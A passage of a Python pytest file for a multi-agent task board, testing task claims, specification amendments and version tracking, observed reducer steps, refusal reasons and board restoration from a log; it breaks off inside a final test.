def test_a_result_names_the_version_its_author_was_handed_not_the_one_it_landed_on() -> None:
    """
    The case amendment exists for. The claimer was handed version one, the
    specification was replaced twice while it worked, and it finished without
    reading either. "Completed against version three" would be the board vouching
    for a reading that never happened.
    """
    snap = _reduced(
        *_claimed_by_dev(_V1),
        TaskAmended("t1", detail="second", node_id=_LEAD),
        TaskAmended("t1", detail="third"),
        TaskCompleted(_DEV, "t1", at=9.0, result="built"),
    )

    assert (snap.tasks["t1"].version, snap.tasks["t1"].completed_version) == (3, 1)


def test_amending_a_finished_task_leaves_its_result_against_the_version_it_was_written_to() -> None:
    snap = _reduced(
        *_declared_v1(),
        TaskAmended("t1", detail="second"),
        TaskClaimRequested(_DEV, request_id="k1", task_id="t1"),
        TaskCompleted(_DEV, "t1", at=9.0, result="built"),
        TaskAmended("t1", detail="third"),
    )

    task = snap.tasks["t1"]
    assert (task.version, task.completed_version) == (3, 2)
    assert task.superseded[task.completed_version - 1].detail == "second"


def test_a_task_nobody_finished_has_no_completed_version_and_a_release_forgets_the_claim() -> None:
    claimed = _reduced(*_claimed_by_dev(_V1))
    released = _reduced_from(claimed, TaskReleased(_DEV, "t1"))
    again = _reduced_from(
        released,
        TaskAmended("t1", detail="second"),
        TaskClaimRequested(_QA, request_id="k2", task_id="t1"),
    )

    assert (claimed.tasks["t1"].claimed_version, claimed.tasks["t1"].completed_version) == (1, None)
    assert released.tasks["t1"].claimed_version is None
    assert again.tasks["t1"].claimed_version == 2


def test_a_holder_shown_a_later_version_completes_against_that_one() -> None:
    snap = _reduced(
        *_claimed_by_dev(_V1),
        TaskAmended("t1", detail="second"),
        TaskAmended("t1", detail="third"),
        TaskVersionHanded(_DEV, "t1", version=2),
        TaskCompleted(_DEV, "t1", at=9.0, result="built"),
    )

    assert (snap.tasks["t1"].version, snap.tasks["t1"].completed_version) == (3, 2)


@pytest.mark.parametrize(
    ("who", "version"),
    [(_QA, 2), (_LEAD, 2), (_DEV, 4), (_DEV, 1)],
    ids=["another agent", "the amender", "a version it never had", "backwards"],
)
def test_a_version_is_recorded_as_handed_only_to_the_holder_and_only_forward(
    who: NodeId, version: int
) -> None:
    """
    The stamp is a statement that this holder was shown this text. Each of these
    would make it one about somebody else, about a text that does not exist, or
    take back a showing that happened.
    """
    held = _reduced(
        *_claimed_by_dev(_V1),
        TaskAmended("t1", detail="second", node_id=_LEAD),
        TaskAmended("t1", detail="third"),
        TaskVersionHanded(_DEV, "t1", version=2),
    )
    after = _reduced_from(held, TaskVersionHanded(who, "t1", version=version))

    assert held.tasks["t1"].claimed_version == 2
    assert after.tasks["t1"] is held.tasks["t1"]


@pytest.mark.parametrize(("version", "recorded"), [(0, None), (-1, None), (1, 1), (2, 2)])
def test_a_handed_version_is_at_least_one_when_the_claim_recorded_none(
    version: int, recorded: int | None
) -> None:
    """
    A claim with no recorded version is the one state in which "not backwards"
    has nothing to compare against, so it is where a version below the first
    would otherwise be taken. No reducer arm leaves a claim that way, which is
    why the board is built by hand.
    """
    claimed = _reduced(*_claimed_by_dev(_V1), TaskAmended("t1", detail="second"))
    unrecorded = dataclasses.replace(
        claimed,
        tasks={"t1": dataclasses.replace(claimed.tasks["t1"], claimed_version=None)},
    )

    after = _reduced_from(unrecorded, TaskVersionHanded(_DEV, "t1", version=version))

    assert after.tasks["t1"].claimed_version == recorded


def test_a_task_its_only_willing_agent_amended_stays_pending_and_holds_what_waits_on_it() -> None:
    """
    What ``_pick_claim`` says about stranding, as behaviour: the amender is
    turned away by id and by a bare claim, the operator's own amendment does not
    lift that, the task queued behind the same file waits with it, and the one
    thing that ends it is another agent of the session taking the task by id.
    """
    from pptmstr.store import _apply

    stuck = _reduced(
        TaskDeclared(Task(id="t1", title="do t1", touches=("a.py",)), node_id=_LEAD),
        TaskAmended("t1", detail="second", node_id=_LEAD),
        TaskDeclared(Task(id="t2", title="do t2", touches=("a.py",)), node_id=_LEAD),
        TaskAmended("t1", detail="third"),
    )
    by_id = _apply(stuck, TaskClaimRequested(_LEAD, request_id="k1", task_id="t1"), 9.0)
    bare = _apply(stuck, TaskClaimRequested(_LEAD, request_id="k2"), 9.0)
    freed = _reduced_from(stuck, TaskClaimRequested(_DEV, request_id="k3", task_id="t1"))

    assert stuck.tasks["t2"].blocked_on(stuck.tasks) == ("t1",)
    assert by_id[1] == (ClaimSettled("k1", None, ClaimRefusal.AMENDED_BY_YOU),)
    assert bare[1] == (ClaimSettled("k2", None, ClaimRefusal.NOTHING_CLAIMABLE),)
    assert by_id[0].tasks == bare[0].tasks == stuck.tasks
    assert freed.tasks["t1"].claimed_by == _DEV


def test_a_version_cannot_be_handed_on_a_task_nobody_holds_open_or_that_is_not_there() -> None:
    finished = _reduced(
        *_claimed_by_dev(_V1),
        TaskCompleted(_DEV, "t1", at=3.0),
        TaskAmended("t1", detail="second"),
    )
    released = _reduced(*_claimed_by_dev(_V1), TaskReleased(_DEV, "t1"), TaskAmended("t1", "2"))

    for snap in (finished, released, Snapshot.empty()):
        after = _reduced_from(snap, TaskVersionHanded(_DEV, "t1", version=2))
        assert dict(after.tasks) == dict(snap.tasks)
    assert finished.tasks["t1"].completed_version == 1


def test_amending_a_task_that_is_not_there_creates_nothing_and_says_so_when_asked() -> None:
    from pptmstr.store import _apply

    before, refused, after = _amend(_LEAD, "x", after=())
    _, unasked = _apply(before, TaskAmended("t1", detail="x"), 1.0)

    assert refused is TaskRefusal.NO_SUCH_TASK
    assert dict(after.tasks) == {} and unasked == ()


def _reduced_from(snap: Snapshot, *intents: object) -> Snapshot:
    from pptmstr.store import _apply

    for at, intent in enumerate(intents, start=100):
        snap, _ = _apply(snap, intent, float(at))  # type: ignore[arg-type]
    return snap


# The generated form of the same property. One task, four parties, and every
# order of declare / claim / release / amend / show a version / complete a seed
# produces.

_PARTIES: tuple[NodeId | None, ...] = (None, _LEAD, _DEV, _QA)
_TEXTS = ("first", "second", "third")
_PROPERTIES: tuple[str | None, ...] = (None, None, "never lose a row.", "")


class _Expected:
    """
    What the board should hold, kept by a model that shares no code with the
    reducer: the texts in order, who holds the task, and what each party was
    handed.
    """

    def __init__(self, declarer: NodeId) -> None:
        self.declarer = declarer
        # Every specification the task has had, current last.
        self.texts: list[tuple[str, str]] = [("first", "")]
        self.authors: list[NodeId | None] = [declarer]
        self.holder: NodeId | None = None
        self.finished = False
        # Everyone who has ever taken the task, and every agent that replaced
        # its specification. Neither is ever emptied.
        self.took: set[NodeId] = set()
        self.rewrote: set[NodeId] = set()
        self.handed: int | None = None

    def may_amend(self, who: NodeId | None) -> TaskRefusal | None:
        if who is None:
            return None
        if who != self.declarer:
            return TaskRefusal.NOT_THE_DECLARER
        if who in self.took:
            return TaskRefusal.AMENDER_HELD_IT
        return None


def _amendment_walk(seed: int) -> tuple[list[str], Snapshot]:
    """
    One generated history, checked after every step. Returns what happened, so a
    test can ask whether the seeds between them reached every outcome.
    """
    from pptmstr.effects import TaskWriteSettled
    from pptmstr.store import _apply

    rng = random.Random(seed)
    declarer = rng.choice((_LEAD, _DEV))
    expected = _Expected(declarer)
    snap = _reduced(TaskDeclared(Task(id="t1", title="x", detail="first"), node_id=declarer))
    seen: list[str] = []

    for step in range(rng.randint(4, 14)):
        at = 10.0 + step
        before = snap.tasks["t1"]
        move = rng.choice(("claim", "release", "amend", "amend", "complete", "hand"))
        agent = rng.choice((_LEAD, _DEV, _QA))

        if move == "claim":
            by_id = rng.choice(("t1", None))
            snap, effects = _apply(
                snap, TaskClaimRequested(agent, request_id="k", task_id=by_id), at
            )
            (claim,) = effects
            assert isinstance(claim, ClaimSettled)
            free = expected.holder is None
            # A bare claim also skips a task the agent gave back; that is the
            # reducer's older rule and is read off the record here, not modelled.
            declined = by_id is None and agent in before.released_by
            assert (claim.task is None) == (claim.refusal is not None), (seed, step)
            if free and agent in expected.rewrote:
                assert claim.task is None, (seed, step)
                if by_id is not None:
                    assert claim.refusal is ClaimRefusal.AMENDED_BY_YOU, (seed, step)
                seen.append(TaskRefusal.CLAIMER_AMENDED_IT.value)
            elif free and not declined:
                assert claim.task is not None, (seed, step)
                expected.holder, expected.handed = agent, len(expected.texts)
                expected.took.add(agent)
                seen.append("claimed")
        elif move == "release":
            snap, _ = _apply(snap, TaskReleased(agent, "t1", at=at), at)
            if expected.holder == agent and not expected.finished:
                expected.holder, expected.handed = None, None
                seen.append("released")
        elif move == "hand":
            shown = rng.randint(0, len(expected.texts) + 1)
            snap, _ = _apply(snap, TaskVersionHanded(agent, "t1", version=shown), at)
            if (
                expected.holder == agent
                and not expected.finished
                and expected.handed is not None
                and expected.handed <= shown <= len(expected.texts)
            ):
                seen.append("handed a later version" if shown > expected.handed else "handed")
                expected.handed = shown
        elif move == "complete":
            snap, _ = _apply(snap, TaskCompleted(agent, "t1", at=at, result="r"), at)
            if expected.holder == agent and not expected.finished:
                expected.finished = True
                seen.append(
                    "completed stale" if expected.handed != len(expected.texts) else "completed"
                )
        else:
            who = rng.choice(_PARTIES)
            detail, held_to = rng.choice(_TEXTS), rng.choice(_PROPERTIES)
            snap, effects = _apply(
                snap,
                TaskAmended("t1", detail, node_id=who, property=held_to, request_id="a", at=at),
                at,
            )
            (settled,) = effects
            assert isinstance(settled, TaskWriteSettled)
            # (a) who succeeded.
            assert settled.refusal is expected.may_amend(who), (seed, step, who)
            if settled.refusal is None:
                wanted = (detail, expected.texts[-1][1] if held_to is None else held_to)
                if wanted != expected.texts[-1]:
                    expected.texts.append(wanted)
                    expected.authors.append(who)
                    if who is not None:
                        expected.rewrote.add(who)
                    seen.append(
                        "amended by the operator" if who is None else "amended by its declarer"
                    )
                else:
                    seen.append("amended to itself")
            else:
                seen.append(settled.refusal.value)
                assert snap.tasks["t1"] is before
            # The property as stated, from the two records alone: a changed
            # specification was changed by the operator, or by the declarer while
            # it did not hold the task.
            after = snap.tasks["t1"]
            if (after.detail, after.property) != (before.detail, before.property):
                assert who is None or (who == before.declared_by and who != before.claimed_by)
        # And from the record alone, whatever the move was: no agent has both
        # replaced this task's specification and held it.
        assert not any(snap.tasks["t1"].was_amended_by(node) for node in snap.tasks["t1"].held_by)

        task = snap.tasks["t1"]
        # (b) every text the task has had, in order, and who wrote each.
        history = [(v.detail, v.property) for v in task.superseded]
        assert [*history, (task.detail, task.property)] == expected.texts, (seed, step)
        assert [task.declared_by, *(v.replaced_by for v in task.superseded)] == expected.authors
        assert task.superseded[: len(before.superseded)] == before.superseded
        assert task.version == len(expected.texts)
        # (c) the version a result was written against.
        assert task.completed_version == (expected.handed if expected.finished else None)
        assert task.claimed_version == expected.handed
        assert set(task.held_by) == expected.took and len(task.held_by) == len(expected.took)

    return seen, snap


_WALKS = range(300)


@pytest.mark.parametrize("seed", _WALKS)
def test_a_specification_is_replaced_only_by_its_setter_and_every_text_stays_readable(
    seed: int,
) -> None:
    _amendment_walk(seed)


def test_the_generated_histories_reach_every_outcome_the_property_names() -> None:
    """
    A generator that never amended while the declarer held the task would pass the
    walk above without having tested it.
    """
    seen = {outcome for seed in _WALKS for outcome in _amendment_walk(seed)[0]}

    assert seen == {
        "claimed",
        "released",
        "completed",
        "completed stale",
        "handed",
        "handed a later version",
        "amended by the operator",
        "amended by its declarer",
        "amended to itself",
        TaskRefusal.NOT_THE_DECLARER.value,
        TaskRefusal.AMENDER_HELD_IT.value,
        TaskRefusal.CLAIMER_AMENDED_IT.value,
    }


# -- an observer sees every step -------------------------------------------------------


def test_every_intent_of_a_batch_is_shown_to_the_observer_as_the_step_it_made() -> None:
    """
    The board log is derived from what the observer is shown. Each call carries
    the snapshot the intent was applied to and the one it left, so the steps
    chain; an intent that changed nothing is shown too, as a step between one
    snapshot and itself.
    """
    store = Store()
    store.apply(spawn(ROOT))
    start = store.snapshot()
    intents: list[Intent] = [
        TaskDeclared(Task(id="t1", title="T"), ROOT),
        StateChanged(("nobody", None), AgentState.THINKING),
        TaskClaimRequested(ROOT, request_id="k1", task_id="t1"),
    ]
    seen: list[tuple[Snapshot, Intent, Snapshot, float]] = []

    store.apply_all(intents, now=12.5, observe=lambda *step: seen.append(step))

    assert [step[1] for step in seen] == intents
    assert [step[3] for step in seen] == [12.5, 12.5, 12.5]
    assert seen[0][0] is start and seen[-1][2] is store.snapshot()
    assert all(earlier[2] is later[0] for earlier, later in zip(seen, seen[1:], strict=False))
    assert seen[1][0] is seen[1][2], "the intent for a node nobody has"
    assert "t1" not in seen[0][0].tasks and seen[0][2].tasks["t1"].claimed_by is None
    assert seen[2][2].tasks["t1"].claimed_by == ROOT


def test_one_intent_applied_alone_goes_past_the_same_observer() -> None:
    """``Store.apply`` is a batch of one: there is no way in that is not observed."""
    store = Store()
    start = store.snapshot()
    seen: list[tuple[Snapshot, Intent, Snapshot, float]] = []

    store.apply(spawn(ROOT), now=3.0, observe=lambda *step: seen.append(step))

    assert seen == [(start, spawn(ROOT), store.snapshot(), 3.0)]
    assert seen[0][0] is start and seen[0][2] is store.snapshot()


def test_the_only_call_into_the_reducer_is_the_observed_one() -> None:
    """
    Read off the source: ``_apply`` is called from one place in ``Store``, and
    that place is the loop that calls the observer. A second caller would be a
    way to change the board that the log never hears of.
    """
    source = pathlib.Path(__file__).parent.parent / "pptmstr" / "store" / "__init__.py"
    store_class = next(
        node
        for node in ast.parse(source.read_text()).body
        if isinstance(node, ast.ClassDef) and node.name == "Store"
    )
    callers = [
        method.name
        for method in store_class.body
        if isinstance(method, ast.FunctionDef)
        for call in ast.walk(method)
        if isinstance(call, ast.Call)
        and isinstance(call.func, ast.Name)
        and call.func.id == "_apply"
    ]

    assert callers == ["apply_all"]


def test_an_observer_that_raises_leaves_the_store_where_the_batch_found_it() -> None:
    store = Store()
    start = store.snapshot()

    def broken(*step: object) -> None:
        raise RuntimeError("the writer is gone")

    with pytest.raises(RuntimeError):
        store.apply_all([spawn(ROOT), spawn(CHILD, ROOT)], observe=broken)

    assert store.snapshot() is start


# -- why a claim won nothing -----------------------------------------------------------

_BUILDER: NodeId = ("sess-1", "agent-b")


def _claimed_board() -> Store:
    """
    One of each thing a named claim can meet: free, held by another, held by the
    asker, finished, closed by the operator, withdrawn, waiting, amended by the
    asker, and another session's.
    """
    store = Store()
    for task_id in ("free", "theirs", "mine", "done"):
        store.apply(TaskDeclared(Task(id=task_id, title=task_id), ROOT))
    store.apply(TaskDeclared(Task(id="waits", title="waits", depends_on=("free",)), ROOT))
    store.apply(TaskDeclared(Task(id="elsewhere", title="elsewhere"), OTHER))
    store.apply(TaskClaimRequested(_BUILDER, request_id="k", task_id="theirs"))
    store.apply(TaskClaimRequested(CHILD, request_id="k", task_id="mine"))
    store.apply(TaskClaimRequested(_BUILDER, request_id="k", task_id="done"))
    store.apply(TaskCompleted(_BUILDER, "done", at=1.0))
    store.apply(TaskDeclared(Task(id="own", title="own"), CHILD))
    store.apply(TaskAmended("own", "a second text", node_id=CHILD))
    for task_id in ("shut", "dropped"):
        store.apply(TaskDeclared(Task(id=task_id, title=task_id), ROOT))
    store.apply(TaskClosed("shut", "not wanted"))
    store.apply(TaskWithdrawn(ROOT, "dropped", "not wanted"))
    return store


@pytest.mark.parametrize(
    ("task_id", "why"),
    [
        ("nowhere", ClaimRefusal.NOT_ON_YOUR_BOARD),
        ("elsewhere", ClaimRefusal.NOT_ON_YOUR_BOARD),
        ("theirs", ClaimRefusal.HELD),
        ("mine", ClaimRefusal.ALREADY_YOURS),
        ("done", ClaimRefusal.COMPLETE),
        ("shut", ClaimRefusal.CLOSED),
        ("dropped", ClaimRefusal.WITHDRAWN),
        ("waits", ClaimRefusal.WAITING),
        ("own", ClaimRefusal.AMENDED_BY_YOU),
    ],
)
def test_a_claim_that_won_nothing_says_which_of_its_causes_it_met(
    task_id: str, why: ClaimRefusal
) -> None:
    """
    Each is a different mistake with a different recovery, and the reply is the
    only place the reducer's reason can travel: without it the tool can only
    list every cause and send the agent to read the board.
    """
    store = _claimed_board()
    before = store.snapshot()

    effects = store.apply(TaskClaimRequested(CHILD, request_id="k7", task_id=task_id))

    assert effects == (ClaimSettled(request_id="k7", task=None, refusal=why),)
    assert store.snapshot().tasks == before.tasks


def test_a_claim_that_won_a_task_carries_no_reason_and_a_bare_one_that_did_not_says_so() -> None:
    store = _claimed_board()

    (won,) = store.apply(TaskClaimRequested(CHILD, request_id="k1", task_id="free"))
    assert isinstance(won, ClaimSettled)
    assert won.task is not None and won.refusal is None

    # What is left is held, finished, waiting on a task that is taken and not
    # finished, or this agent's own rewrite.
    (bare,) = store.apply(TaskClaimRequested(CHILD, request_id="k2"))
    assert bare == ClaimSettled("k2", None, ClaimRefusal.NOTHING_CLAIMABLE)


# -- a board from its log ----------------------------------------------------------------

_CLOCK = Clock(wall=5_000.0, monotonic=100.0)
_OLD_BUILDER: NodeId = ("sess-1", "old-builder")


def _wall(seconds_ago: float) -> float:
    return _CLOCK.wall - seconds_ago


def _logged(*records: boardlog.Record) -> boardlog.Board:
    return boardlog.restore(records)


def _records_of_one_claimed() -> tuple[boardlog.Record, ...]:
    return (
        boardlog.Declared(
            at=_wall(50.0),
            task_id="t1",
            title="T",
            declared_by="lead",
            declared_by_id=("sess-1",),
        ),
        boardlog.Claimed(at=_wall(40.0), task_id="t1", by="builder-2", by_id=_OLD_BUILDER),
    )


def _one_claimed() -> boardlog.Board:
    """A log in which the lead declared a task and a builder was holding it."""
    return _logged(*_records_of_one_claimed())


def _restore(store: Store, board: boardlog.Board, session_id: str = "sess-1") -> None:
    assert store.apply(BoardRestored(session_id, board, _CLOCK), now=_CLOCK.monotonic) == ()


def test_a_restored_board_is_in_the_store_as_tasks_and_concerns_of_its_session() -> None:
    board = _logged(
        boardlog.Declared(
            at=_wall(50.0),
            task_id="t1",
            title="T",
            declared_by="lead",
            detail="the text",
            touches=("a.py",),
            basis="read",
            property="never short",
            declared_by_id=("sess-1",),
        ),
        boardlog.Claimed(at=_wall(40.0), task_id="t1", by="builder-2", by_id=_OLD_BUILDER),
        boardlog.Completed(
            at=_wall(30.0),
            task_id="t1",
            by="builder-2",
            result="3/3",
            basis="run",
            not_run="",
            by_id=_OLD_BUILDER,
        ),
        boardlog.Posted(
            at=_wall(20.0),
            concern_id="c1",
            sender="builder-2",
            recipient="lead",
            subject="s",
            body="b",
            task_id="t1",
            incident=True,
            sender_id=_OLD_BUILDER,
            recipient_id=("sess-1",),
        ),
    )
    store = Store()

    _restore(store, board)

    snap = store.snapshot()
    assert snap.tasks["t1"] == Task(
        id="t1",
        title="T",
        detail="the text",
        touches=("a.py",),
        claimed_by=_OLD_BUILDER,
        state=TaskState.COMPLETED,
        declared_at=50.0,
        completed_at=70.0,
        declared_by=ROOT,
        result="3/3",
        basis=Basis.READ,
        result_basis=Basis.RUN,
        property="never short",
        not_run="",
        claimed_version=1,
        held_by=(_OLD_BUILDER,),
    )
    assert snap.concerns["c1"] == Concern(
        id="c1",
        sender=_OLD_BUILDER,
        recipient=ROOT,
        subject="s",
        body="b",
        posted_at=80.0,
        task_id="t1",
        incident=True,
        channel=None,
    )
    report = snap.restores["sess-1"]
    assert (report.tasks, report.concerns, report.unplaced) == (1, 1, ())
    assert report.at == _CLOCK.monotonic and report.adoptable and not report.short
    assert dict(report.parties) == {_OLD_BUILDER: "builder-2"}


def test_the_same_board_handed_over_twice_is_not_a_second_step() -> None:
    store = Store()
    _restore(store, _one_claimed())
    once = store.snapshot()

    _restore(store, _one_claimed())

    assert store.snapshot() is once


def test_a_restored_id_another_session_already_has_is_left_out_and_never_written_over() -> None:
    """
    Task ids are one namespace for every session and leads choose them by hand.
    The live session keeps its task, as the very object it was; the restored
    session's is reported as not placed, and the rest of its board is placed.
    """
    store = Store()
    store.apply(TaskDeclared(Task(id="t1", title="theirs"), OTHER))
    theirs_too = Concern(
        id="c1", sender=OTHER, recipient=OTHER, subject="s", body="b", posted_at=1.0, channel=None
    )
    store.apply(ConcernPosted(OTHER, theirs_too))
    theirs, their_concern = store.snapshot().tasks["t1"], store.snapshot().concerns["c1"]
    board = _logged(
        *(
            boardlog.Declared(
                at=_wall(50.0 - n),
                task_id=task_id,
                title="ours",
                declared_by="lead",
                declared_by_id=("sess-1",),
            )
            for n, task_id in enumerate(("t1", "t2"))
        ),
        boardlog.Posted(
            at=_wall(9.0),
            concern_id="c1",
            sender="lead",
            recipient="lead",
            subject="ours",
            body="b",
            sender_id=("sess-1",),
            recipient_id=("sess-1",),
        ),
    )

    _restore(store, board)

    snap = store.snapshot()
    assert snap.tasks["t1"] is theirs and snap.concerns["c1"] is their_concern is theirs_too
    assert snap.tasks["t2"].title == "ours" and snap.tasks["t2"].belongs_to("sess-1")
    report = snap.restores["sess-1"]
    assert report.unplaced == (
        NotPlaced("task", "t1", Unplaced.OTHER_SESSION_HAS_ID, holder="sess-2"),
        NotPlaced("concern", "c1", Unplaced.OTHER_SESSION_HAS_ID, holder="sess-2"),
    )
    assert (report.tasks, report.concerns) == (1, 0)
    assert report.short and not report.adoptable and not report.refused
    # And a second application finds the same collision and changes nothing.
    _restore(store, board)
    assert store.snapshot() is snap


def test_a_store_that_holds_another_board_for_the_session_takes_nothing_and_says_so() -> None:
    """
    The session is live in this store and has moved on: its task is finished here
    and held in the log, and it has declared one the log has never heard of. No
    part of the logged board is laid over that, including the logged task whose
    id is free.
    """
    store = Store()
    store.apply(TaskDeclared(Task(id="t1", title="T", declared_at=50.0), ROOT))
    store.apply(TaskClaimRequested(_OLD_BUILDER, request_id="k", task_id="t1"))
    store.apply(TaskCompleted(_OLD_BUILDER, "t1", at=60.0))
    store.apply(TaskDeclared(Task(id="newer", title="N"), ROOT))
    before = store.snapshot()
    board = _logged(
        *_records_of_one_claimed(),
        boardlog.Declared(
            at=_wall(10.0),
            task_id="t9",
            title="free id",
            declared_by="lead",
            declared_by_id=("sess-1",),
        ),
    )

    _restore(store, board)

    snap = store.snapshot()
    assert dict(snap.tasks) == dict(before.tasks)
    assert all(snap.tasks[task_id] is task for task_id, task in before.tasks.items())
    report = snap.restores["sess-1"]
    assert report.refused and not report.adoptable and report.at is None
    assert (report.tasks, report.concerns) == (0, 0)
    assert set(report.unplaced) == {
        NotPlaced("task", "t1", Unplaced.STORE_DIFFERS),
        NotPlaced("task", "newer", Unplaced.STORE_ONLY),
        NotPlaced("task", "t9", Unplaced.WITHHELD),
    }
    assert dict(report.parties) == {}, "a party of a board that was not placed is not on it"


def test_a_refused_restore_leaves_the_earlier_one_standing_in_the_report() -> None:
    """
    The board was restored, the session moved on, and the log is handed over
    again. The refusal is reported; the instant the restore is dated from and the
    parties it named are the earlier restore's, because its tasks are still there.
    """
    store = Store()
    _restore(store, _one_claimed())
    placed = store.snapshot().restores["sess-1"]
    store.apply(TaskDeclared(Task(id="newer", title="N"), ROOT))

    _restore(store, _one_claimed())

    report = store.snapshot().restores["sess-1"]
    assert report.refused and not report.adoptable
    assert (report.at, report.parties) == (placed.at, placed.parties)
    assert report.unplaced == (NotPlaced("task", "newer", Unplaced.STORE_ONLY),)
    assert store.snapshot().left_behind(_OLD_BUILDER) == "builder-2"


def test_what_the_log_could_not_give_is_carried_and_ends_adoption() -> None:
    """
    A stray record, a contested one and damage are the log's own shortness. The
    board is placed as far as it goes; the report says it is short and that
    nothing should be appended behind it.
    """
    stray = boardlog.Claimed(at=_wall(1.0), task_id="never-declared", by="x")
    second_claim = boardlog.Claimed(
        at=_wall(2.0), task_id="t1", by="builder", by_id=("sess-1", "b")
    )
    log = codec.Log(
        records=(*_records_of_one_claimed(), stray, second_claim),
        damage=codec.Damage(ordinal=4, reason="missing", unread=3),
    )
    store = Store()

    _restore(store, boardlog.restore_log(log))

    report = store.snapshot().restores["sess-1"]
    assert store.snapshot().tasks["t1"].claimed_by == _OLD_BUILDER
    assert (report.tasks, report.unplaced) == (1, ())
    assert (report.log_stray, report.log_contested, report.log_unrecognised) == (1, 1, 0)
    assert report.log_stopped == 0
    assert report.log_damage == "unreadable from record 4: missing, 3 record(s) behind it unread"
    assert report.log_short and report.short and not report.adoptable


def test_shortness_is_the_boards_own_answer_and_not_a_recount_of_it() -> None:
    """
    ``Board.short`` has more reasons than the report itemises, and can gain one.
    The report carries the answer it was given.
    """

    class Short(boardlog.Board):
        __slots__ = ()

        @property
        def short(self) -> bool:
            return True

    store = Store()
    _restore(store, Short(tasks=_one_claimed().tasks))
    stopped = Store()
    marker = codec.RecordingStopped(at=_wall(1.0), reason="disk full")
    _restore(stopped, _logged(*_records_of_one_claimed(), marker))
    halted = stopped.snapshot().restores["sess-1"]
    assert (halted.log_stopped, halted.log_short, halted.adoptable) == (1, True, False)

    report = store.snapshot().restores["sess-1"]
    assert report.log_short and not report.adoptable
    assert (report.log_damage, report.log_stray, report.log_contested) == (None, 0, 0)


def _task(**fields: Any) -> RestoredTask:
    made = RestoredTask(
        id="t1",
        title="T",
        declared_by=ROOT,
        versions=(boardlog.TaskVersion(_wall(50.0), "the text", ROOT),),
    )
    return dataclasses.replace(made, **fields)


def _placed(*tasks: RestoredTask, concerns: tuple[RestoredConcern, ...] = ()) -> Snapshot:
    store = Store()
    _restore(store, boardlog.Board(tasks=tasks, concerns=concerns))
    return store.snapshot()


_SECOND = boardlog.TaskVersion(_wall(45.0), "a second text", _OLD_BUILDER)


@pytest.mark.parametrize(
    ("task", "why"),
    [
        (_task(state=TaskState.CLAIMED), Unplaced.INCOHERENT),
        (_task(state=TaskState.COMPLETED, completed_at=1.0), Unplaced.INCOHERENT),
        (_task(state=TaskState.CLAIMED, holder=_OLD_BUILDER), Unplaced.INCOHERENT),
        (
            _task(state=TaskState.COMPLETED, holder=_OLD_BUILDER, held_by=(_OLD_BUILDER,)),
            Unplaced.INCOHERENT,
        ),
        (
            _task(
                state=TaskState.CLAIMED,
                holder=_OLD_BUILDER,
                held_by=(_OLD_BUILDER,),
                claimed_version=2,
            ),
            Unplaced.INCOHERENT,
        ),
        (_task(versions=(_task().versions[0], _SECOND)), Unplaced.INCOHERENT),
        (
            _task(
                versions=(
                    _task().versions[0],
                    dataclasses.replace(_SECOND, by=ROOT),
                ),
                held_by=(ROOT,),
            ),
            Unplaced.INCOHERENT,
        ),
        (_task(versions=()), Unplaced.INCOHERENT),
        (_task(declared_by=OTHER), Unplaced.NOT_THIS_SESSIONS),
        (_task(depends_on=("t1",)), Unplaced.WOULD_CYCLE),
    ],
    ids=[
        "held by nobody",
        "finished by nobody",
        "held by an agent that never claimed it",
        "finished at no time",
        "handed a version it has not had",
        "amended by an agent that did not declare it",
        "amended by a declarer that has held it",
        "no text at all",
        "declared by another session",
        "waits on itself",
    ],
)
def test_a_task_the_reducer_could_not_have_left_is_not_placed(
    task: RestoredTask, why: Unplaced
) -> None:
    """
    A board is a value anybody can build. What it says is placed only where the
    store's own arms could have said it.
    """
    snap = _placed(task)

    assert "t1" not in snap.tasks
    assert snap.restores["sess-1"].unplaced == (NotPlaced("task", "t1", why),)
    assert not snap.restores["sess-1"].adoptable


def test_a_restored_task_is_spelled_the_way_a_declaration_spells_it() -> None:
    snap = _placed(
        _task(
            touches=("./a.py", "a.py"),
            versions=(
                boardlog.TaskVersion(_wall(50.0), "the text", ROOT, "measured", "  two   words "),
            ),
        )
    )

    task = snap.tasks["t1"]
    assert task.touches == ("a.py",) and task.property == "two words"
    assert task.basis is None, "a basis this build has no member for reads as unstated"
    assert snap.restores["sess-1"].unplaced == ()


_OLD_CLAIM = {"state": TaskState.CLAIMED, "holder": _OLD_BUILDER, "held_by": (_OLD_BUILDER,)}


@pytest.mark.parametrize(
    "said",
    [
        {"holder": _OLD_BUILDER, "held_by": (_OLD_BUILDER,)},
        {"claimed_version": 1},
        {"completed_at": 3.0},
        {"result": "smuggled"},
        {"result_basis": "run"},
        {"not_run": ""},
        {**_OLD_CLAIM, "completed_at": 3.0},
        {**_OLD_CLAIM, "result": "smuggled"},
        {**_OLD_CLAIM, "result_basis": "run"},
        {**_OLD_CLAIM, "not_run": "the probe"},
    ],
    ids=lambda said: ",".join(k for k in said if k not in {"state", "held_by"}),
)
def test_a_task_that_says_more_than_its_state_has_is_left_out_and_the_board_is_short(
    said: dict[str, Any],
) -> None:
    """
    A holder on a task nobody holds, a result on one nobody finished. Placing
    the task without them would be a board the log does not describe, and the
    report would call it whole -- which is what says a record may be appended
    behind the log.
    """
    snap = _placed(_task(**said))

    report = snap.restores["sess-1"]
    assert "t1" not in snap.tasks
    assert report.unplaced == (NotPlaced("task", "t1", Unplaced.INCOHERENT),)
    assert report.short and not report.adoptable


def test_the_held_task_those_cases_start_from_is_itself_placed() -> None:
    snap = _placed(_task(**_OLD_CLAIM))

    assert snap.tasks["t1"].claimed_by == _OLD_BUILDER
    assert snap.restores["sess-1"].adoptable


@pytest.mark.parametrize(
    "said",
    [
        {"state": TaskState.CLAIMED, "holder": ("sess-2", "x"), "held_by": (("sess-2", "x"),)},
        {"held_by": (("sess-2", "x"),)},
        {"released_by": (("sess-2", "x"),), "released_at": 3.0},
    ],
    ids=["held", "once held", "given back"],
)
def test_a_task_another_sessions_agent_is_said_to_have_held_is_not_placed(
    said: dict[str, Any],
) -> None:
    """
    No claim crosses sessions, so the log is describing a board the store never
    held -- and placed, the row would show this session's task in a stranger's
    hands.
    """
    snap = _placed(_task(**said))

    report = snap.restores["sess-1"]
    assert "t1" not in snap.tasks
    assert report.unplaced == (NotPlaced("task", "t1", Unplaced.INCOHERENT),)
    assert dict(report.parties) == {}, "another session's agent is not a party of this board"


def test_a_restored_task_never_waits_on_and_a_concern_never_points_at_a_strangers_task() -> None:
    """
    The session's own ``t1`` is left out because another session has the id.
    What was restored around it named *that* task: the dependent goes on waiting
    for it as for a task that is missing, whatever the stranger's ``t1`` does,
    and the concern about it is about a task this board does not have.
    """
    store = Store()
    builder: NodeId = ("sess-2", "b")
